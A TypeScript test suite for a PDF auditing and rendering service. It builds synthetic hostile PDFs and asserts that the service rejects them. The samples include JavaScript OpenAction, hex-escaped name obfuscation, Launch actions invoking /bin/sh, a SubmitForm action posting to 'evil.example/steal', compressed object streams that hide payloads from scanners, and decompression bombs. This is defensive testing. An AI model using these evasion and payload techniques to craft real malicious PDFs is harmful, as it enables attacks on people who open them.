import assert from "node:assert/strict";
import { deflateSync } from "node:zlib";
import { test } from "node:test";
import { auditPdfStructure, PdfAuditError } from "../server/pdf-audit.ts";
import { createPdfRenderer } from "../server/pdf-renderer.ts";
import { buildSyntheticPdf } from "./pdf-fixture.ts";

/** Assemble raw PDF indirect objects into a syntactically valid PDF with accurate xref offsets. */
function assemblePdf(
  objects: ReadonlyArray<{ id: number; body: string | Buffer }>,
  trailerExtra = "",
): Buffer {
  const parts: Buffer[] = [Buffer.from("%PDF-1.5\n", "latin1")];
  let offset = parts[0]!.length;
  const offsets = new Map<number, number>();
  let maxId = 0;

  for (const obj of objects) {
    maxId = Math.max(maxId, obj.id);
    offsets.set(obj.id, offset);
    const head = Buffer.from(`${obj.id} 0 obj\n`, "latin1");
    const body = typeof obj.body === "string" ? Buffer.from(obj.body, "latin1") : obj.body;
    const tail = Buffer.from("\nendobj\n", "latin1");
    parts.push(head, body, tail);
    offset += head.length + body.length + tail.length;
  }

  const xrefOffset = offset;
  let xref = `xref\n0 ${maxId + 1}\n0000000000 65535 f \n`;
  for (let id = 1; id <= maxId; id += 1) {
    const pos = offsets.get(id);
    xref += pos !== undefined ? `${String(pos).padStart(10, "0")} 00000 n \n` : "0000000000 65535 f \n";
  }
  xref += `trailer\n<< /Size ${maxId + 1} /Root 1 0 R ${trailerExtra}>>\nstartxref\n${xrefOffset}\n%%EOF\n`;
  parts.push(Buffer.from(xref, "latin1"));
  return Buffer.concat(parts);
}

function makeStreamBody(dictEntries: string, streamBytes: Buffer): Buffer {
  return Buffer.concat([
    Buffer.from(`<< ${dictEntries} /Length ${streamBytes.length} >>\nstream\n`, "latin1"),
    streamBytes,
    Buffer.from("\nendstream", "latin1"),
  ]);
}

function makeAttackPdf(options: {
  catalogExtra?: string;
  pageExtra?: string;
  extraObjects?: ReadonlyArray<{ id: number; body: string | Buffer }>;
  trailerExtra?: string;
  mediaBox?: string;
}): Buffer {
  const content = Buffer.from("BT /F1 16 Tf 72 700 Td (Test) Tj ET", "latin1");
  return assemblePdf(
    [
      { id: 1, body: `<< /Type /Catalog /Pages 2 0 R ${options.catalogExtra ?? ""}>>` },
      { id: 2, body: "<< /Type /Pages /Kids [3 0 R] /Count 1 >>" },
      {
        id: 3,
        body: `<< /Type /Page /Parent 2 0 R /MediaBox ${options.mediaBox ?? "[0 0 612 792]"} /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R ${options.pageExtra ?? ""}>>`,
      },
      { id: 4, body: makeStreamBody("", content) },
      { id: 5, body: "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>" },
      ...(options.extraObjects ?? []),
    ],
    options.trailerExtra ?? "",
  );
}

/**
 * Build a PDF 1.5 with an actual Flate-compressed `/ObjStm` object stream hiding an
 * arbitrary malicious object inside compressed binary bytes (invisible to raw regex).
 */
function makeObjStmHiddenAttackPdf(hiddenObjectBody: string): Buffer {
  const content = Buffer.from("BT /F1 16 Tf 72 700 Td (Clean page) Tj ET", "latin1");
  const objStmPayload = `6 0 ${hiddenObjectBody}`;
  const compressedObjStm = deflateSync(Buffer.from(objStmPayload, "latin1"));

  // Build objects 1..5 plus compressed ObjStm (object 7) and XRef stream (object 8)
  const parts: Buffer[] = [Buffer.from("%PDF-1.5\n", "latin1")];
  let pos = parts[0]!.length;
  const offsets = new Map<number, number>();
  const addObj = (id: number, body: string | Buffer) => {
    offsets.set(id, pos);
    const head = Buffer.from(`${id} 0 obj\n`, "latin1");
    const raw = typeof body === "string" ? Buffer.from(body, "latin1") : body;
    const tail = Buffer.from("\nendobj\n", "latin1");
    parts.push(head, raw, tail);
    pos += head.length + raw.length + tail.length;
  };

  addObj(1, "<< /Type /Catalog /Pages 2 0 R /Names 6 0 R >>");
  addObj(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>");
  addObj(3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>");
  addObj(4, makeStreamBody("", content));
  addObj(5, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>");
  addObj(7, makeStreamBody(`/Type /ObjStm /N 1 /First ${"6 0 ".length} /Filter /FlateDecode`, compressedObjStm));

  // Build a valid XRef stream (object 8) mapping objects 0..8, with object 6 compressed in ObjStm 7 index 0
  const xrefPos = pos;
  const entry = (type: number, f2: number, f3: number) => {
    const b = Buffer.alloc(6);
    b[0] = type;
    b.writeUInt32BE(f2, 1);
    b[5] = f3;
    return b;
  };
  const xrefData = Buffer.concat([
    entry(0, 0, 255),             // 0: free
    entry(1, offsets.get(1)!, 0), // 1: Catalog
    entry(1, offsets.get(2)!, 0), // 2: Pages
    entry(1, offsets.get(3)!, 0), // 3: Page
    entry(1, offsets.get(4)!, 0), // 4: Contents
    entry(1, offsets.get(5)!, 0), // 5: Font
    entry(2, 7, 0),               // 6: Compressed inside ObjStm 7 at index 0!
    entry(1, offsets.get(7)!, 0), // 7: ObjStm
    entry(1, xrefPos, 0),         // 8: XRef stream itself
  ]);
  const compressedXref = deflateSync(xrefData);
  addObj(8, makeStreamBody("/Type /XRef /Size 9 /Root 1 0 R /W [1 4 1] /Filter /FlateDecode", compressedXref));
  parts.push(Buffer.from(`startxref\n${xrefPos}\n%%EOF\n`, "latin1"));
  return Buffer.concat(parts);
}

test("accepts clean PDFs including harmless URI link annotations", async (t) => {
  const renderer = createPdfRenderer({ idleShutdownMs: 60_000 });
  t.after(async () => { await renderer.close(); });

  const clean = buildSyntheticPdf(["Clean Report Page 1", "Clean Report Page 2"]);
  const info = await renderer.validate("clean-doc", clean);
  assert.equal(info.pageCount, 2);

  // Harmless URI link annotation and literal strings mentioning forbidden names should not false-positive.
  const withUriAndStrings = makeAttackPdf({
    pageExtra: "/Annots [6 0 R]",
    extraObjects: [
      { id: 6, body: "<< /Type /Annot /Subtype /Link /Rect [72 680 200 710] /A << /Type /Action /S /URI /URI (https://example.com) >> /Contents (Notes about /JavaScript and /OpenAction \\(escaped\\)) >>" },
    ],
  });
  const uriInfo = await renderer.validate("clean-uri-doc", withUriAndStrings);
  assert.equal(uriInfo.pageCount, 1);
});

test("blocks JavaScript, hex-escaped obfuscation, OpenAction, AA, Launch, EmbeddedFile, XFA, forms, and RichMedia", async () => {
  const cases: Array<{ name: string; bytes: Buffer; expectedFeature: string }> = [
    {
      name: "OpenAction + JavaScript",
      bytes: makeAttackPdf({
        catalogExtra: "/OpenAction << /Type /Action /S /JavaScript /JS (app.alert('xss')) >>",
      }),
      expectedFeature: "OpenAction",
    },
    {
      name: "Catalog Names JavaScript",
      bytes: makeAttackPdf({
        catalogExtra: "/Names << /JavaScript 6 0 R >>",
        extraObjects: [{ id: 6, body: "<< /Names [(run) << /S /JavaScript /JS (1+1) >>] >>" }],
      }),
      expectedFeature: "JavaScript",
    },
    {
      name: "Hex-escaped /J#61vaScript and /#4A#53 obfuscation",
      bytes: makeAttackPdf({
        catalogExtra: "/Names << /J#61vaScript 6 0 R >>",
        extraObjects: [{ id: 6, body: "<< /S /J#61vaScript /#4A#53 (app.alert(1)) >>" }],
      }),
      expectedFeature: "JavaScript",
    },
    {
      name: "Hex-escaped /O#70enAction",
      bytes: makeAttackPdf({
        catalogExtra: "/O#70enAction << /S /Launch /F (calc.exe) >>",
      }),
      expectedFeature: "OpenAction",
    },
    {
      name: "Additional Actions (/AA) on page",
      bytes: makeAttackPdf({
        pageExtra: "/AA << /O << /Type /Action /S /JavaScript /JS (exploit()) >> >>",
      }),
      expectedFeature: "AA",
    },
    {
      name: "External /Launch action",
      bytes: makeAttackPdf({
        pageExtra: "/Annots [6 0 R]",
        extraObjects: [
          { id: 6, body: "<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /Type /Action /S /Launch /F (/bin/sh) >> >>" },
        ],
      }),
      expectedFeature: "Launch",
    },
    {
      name: "Remote /GoToR and embedded /GoToE actions",
      bytes: makeAttackPdf({
        pageExtra: "/Annots [6 0 R]",
        extraObjects: [
          { id: 6, body: "<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /Type /Action /S /GoToR /F (\\\\evil\\share\\doc.pdf) >> >>" },
        ],
      }),
      expectedFeature: "GoToR",
    },
    {
      name: "Form exfiltration /SubmitForm",
      bytes: makeAttackPdf({
        pageExtra: "/Annots [6 0 R]",
        extraObjects: [
          { id: 6, body: "<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /Type /Action /S /SubmitForm /F (https://evil.example/steal) >> >>" },
        ],
      }),
      expectedFeature: "SubmitForm",
    },
    {
      name: "Embedded executable via /EmbeddedFiles",
      bytes: makeAttackPdf({
        catalogExtra: "/Names << /EmbeddedFiles 6 0 R >>",
        extraObjects: [
          { id: 6, body: "<< /Names [(payload.exe) << /Type /Filespec /F (payload.exe) /EF << /F 7 0 R >> >>] >>" },
          { id: 7, body: makeStreamBody("/Type /EmbeddedFile", Buffer.from("MZfake")) },
        ],
      }),
      expectedFeature: "EmbeddedFiles",
    },
    {
      name: "Dynamic XML form (/XFA)",
      bytes: makeAttackPdf({
        catalogExtra: "/AcroForm << /XFA 6 0 R >>",
        extraObjects: [{ id: 6, body: makeStreamBody("", Buffer.from("<xdp/>")) }],
      }),
      expectedFeature: "XFA",
    },
    {
      name: "RichMedia annotation",
      bytes: makeAttackPdf({
        pageExtra: "/Annots [6 0 R]",
        extraObjects: [{ id: 6, body: "<< /Type /Annot /Subtype /RichMedia /Rect [0 0 100 100] >>" }],
      }),
      expectedFeature: "RichMedia",
    },
    {
      name: "Flate-compressed /ObjStm hiding /JavaScript (invisible to raw text regex)",
      bytes: makeObjStmHiddenAttackPdf("<< /JavaScript << /Names [(evil) << /S /JavaScript /JS (app.alert(1)) >>] >> >>"),
      expectedFeature: "JavaScript",
    },
    {
      name: "Flate-compressed /ObjStm hiding hex-escaped /L#61unch",
      bytes: makeObjStmHiddenAttackPdf("<< /Action << /S /L#61unch /F (evil.exe) >> >>"),
      expectedFeature: "Launch",
    },
  ];

  // Verify the compressed ObjStm test really hides "JavaScript" from raw byte inspection!
  const hiddenCase = cases.find((c) => c.name.includes("hiding /JavaScript"))!;
  assert.equal(hiddenCase.bytes.includes("JavaScript"), false, "Payload must be compressed inside ObjStm");

  for (const item of cases) {
    await assert.rejects(
      auditPdfStructure(item.bytes),
      (error: unknown) => {
        assert.ok(error instanceof PdfAuditError, `${item.name} should throw PdfAuditError`);
        assert.equal(error.reason, "forbidden_feature", `${item.name} expected forbidden_feature`);
        assert.equal(error.detail, item.expectedFeature, `${item.name} detail mismatch`);
        return true;
      },
      `Expected ${item.name} to be blocked`,
    );
  }
});

test("blocks encrypted PDFs, Flate decompression bombs, oversized MediaBox, page bombs, deep nesting, and corrupt PDFs while keeping worker healthy", async (t) => {
  const renderer = createPdfRenderer({
    idleShutdownMs: 60_000,
    maxPages: 5,
    maxStreamDecodedBytes: 128 * 1024, // 128 KiB cap for fast deterministic bomb test
    maxTotalDecodedBytes: 256 * 1024,
  });
  t.after(async () => { await renderer.close(); });

  // 1. Encrypted PDF (trailer /Encrypt)
  const encrypted = makeAttackPdf({
    extraObjects: [{ id: 6, body: "<< /Filter /Standard /V 1 /R 2 /O (01234567890123456789012345678901) /U (01234567890123456789012345678901) /P -4 >>" }],
    trailerExtra: "/Encrypt 6 0 R ",
  });
  await assert.rejects(
    auditPdfStructure(encrypted),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "encrypted",
  );
  await assert.rejects(renderer.validate("atk-encrypted", encrypted));

  // 2. Flate decompression bomb (small ~1 KiB compressed payload expands to 2 MiB of zeros)
  const bombCompressed = deflateSync(Buffer.alloc(2 * 1024 * 1024, 0));
  assert.ok(bombCompressed.length < 16 * 1024, "Bomb should be tiny on wire");
  const flateBomb = makeAttackPdf({
    extraObjects: [{ id: 6, body: makeStreamBody("/Filter /FlateDecode", bombCompressed) }],
  });
  await assert.rejects(
    renderer.validate("atk-flate-bomb", flateBomb),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "decompression_bomb",
  );

  // 3. Hex-escaped /Fl#61teDecode bomb bypass attempt & array filter syntax [/FlateDecode]
  const hexFlateBomb = makeAttackPdf({
    extraObjects: [{ id: 6, body: makeStreamBody("/Filter [/Fl#61teDecode]", bombCompressed) }],
  });
  await assert.rejects(
    renderer.validate("atk-hex-flate-bomb", hexFlateBomb),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "decompression_bomb",
  );

  // 3b. Cumulative multi-stream Flate bomb (each stream < 128 KiB, total > 256 KiB budget)
  const mediumChunk = deflateSync(Buffer.alloc(100 * 1024, 0));
  const multiStreamBomb = makeAttackPdf({
    extraObjects: [
      { id: 6, body: makeStreamBody("/Filter /FlateDecode", mediumChunk) },
      { id: 7, body: makeStreamBody("/Filter /FlateDecode", mediumChunk) },
      { id: 8, body: makeStreamBody("/Filter /FlateDecode", mediumChunk) },
    ],
  });
  await assert.rejects(
    renderer.validate("atk-multi-stream-bomb", multiStreamBomb),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "decompression_bomb",
  );

  // 4. Page count bomb (> maxPages)
  const tooManyPages = buildSyntheticPdf(["P1", "P2", "P3", "P4", "P5", "P6"]);
  await assert.rejects(renderer.validate("atk-page-bomb", tooManyPages), /page preview limit/);

  // 5. Oversized MediaBox dimension bomb (> 14,400 pt)
  const giantMediaBox = makeAttackPdf({ mediaBox: "[0 0 50000 50000]" });
  await assert.rejects(renderer.validate("atk-mediabox", giantMediaBox), /invalid or oversized dimensions/);

  // 6. Zero-page PDF
  const zeroPages = assemblePdf([
    { id: 1, body: "<< /Type /Catalog /Pages 2 0 R >>" },
    { id: 2, body: "<< /Type /Pages /Kids [] /Count 0 >>" },
  ]);
  await assert.rejects(renderer.validate("atk-zero-pages", zeroPages), /no pages/);

  // 7. Deeply nested array complexity bomb (> 64 depth)
  const nested = "[".repeat(80) + "1" + "]".repeat(80);
  const deepNest = makeAttackPdf({
    extraObjects: [{ id: 6, body: `<< /Deep ${nested} >>` }],
  });
  await assert.rejects(
    auditPdfStructure(deepNest),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "excessive_complexity",
  );

  // 7b. Unsupported /ObjStm filter chain fails closed so hidden payloads cannot evade inspection
  const exoticObjStm = makeAttackPdf({
    extraObjects: [
      { id: 6, body: makeStreamBody("/Type /ObjStm /N 1 /First 4 /Filter [/ASCII85Decode /FlateDecode]", Buffer.from("6 0 <<>>")) },
    ],
  });
  await assert.rejects(
    auditPdfStructure(exoticObjStm),
    (err: unknown) => err instanceof PdfAuditError && err.reason === "invalid_structure",
  );

  // 8. Corrupt / truncated PDF with valid %PDF- magic header
  const corrupt = Buffer.from("%PDF-1.4\n1 0 obj\n<< /Type /Catalog\nCORRUPT GARBAGE", "latin1");
  await assert.rejects(renderer.validate("atk-corrupt", corrupt));

  // 9. Worker stays completely healthy after all attacks and validates + renders a clean PDF
  const healthy = buildSyntheticPdf(["Recovered Clean Page"]);
  const info = await renderer.validate("healthy-after-attacks", healthy);
  assert.equal(info.pageCount, 1);
  const page0 = await renderer.renderPage("healthy-after-attacks", () => healthy, 0, 512);
  assert.equal(page0.mime, "image/png");
  assert.equal(Buffer.from(page0.base64, "base64").subarray(0, 8).toString("hex"), "89504e470d0a1a0a");
});
